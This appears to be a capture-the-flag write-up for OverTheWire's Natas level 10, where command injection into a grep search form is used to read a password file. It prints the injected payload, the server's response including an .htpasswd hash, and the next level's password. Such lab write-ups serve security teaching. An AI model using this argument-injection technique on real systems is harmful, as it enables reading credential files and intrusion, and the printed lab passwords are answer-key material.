# How to solve
Following the same idea of *Command Injection* from the previous level, but now we cant use special characters like `;` or `&`, but we still can use the grep command to output the whole content of the `/etc/natas_webpass/natas11` file
# Commands used
So we go for it:

``` shell
/scripts/post_curl_script.sh 10 EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv "needle=.* /etc/natas_webpass/natas11 #&submit=Submit"
```

and the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas10", "pass": "EgjlkzB6E8LJyf2Obt4q7q4ewt5ZWSNv" };</script></head>
<body>
<h1>natas10</h1>
<div id="content">

For security reasons, we now filter on certain characters<br/><br/>
<form>
Find words containing: <input name=needle><input type=submit name=submit value=Search><br><br>
</form>


Output:
<pre>
<br />
<b>Warning</b>:  preg_match(): Allocation of JIT memory failed, PCRE JIT will be disabled. This is likely caused by security restrictions. Either grant PHP permission to allocate executable memory, or set pcre.jit=0 in <b>/var/www/natas/natas10/index.php</b> on line <b>31</b><br />
.htaccess:AuthType Basic
.htaccess: AuthName "Authentication required"
.htaccess: AuthUserFile /var/www/natas/natas10/.htpasswd
.htaccess: require valid-user
.htpasswd:natas10:$apr1$RMLFPxLT$19cKVfQ2O5GgyMXYCZxV51
/etc/natas_webpass/natas11:VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
</pre>

<div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```
# Password for the next level
VUMQDmuITOEHzhviLE5V0VG9cPMQkyxd
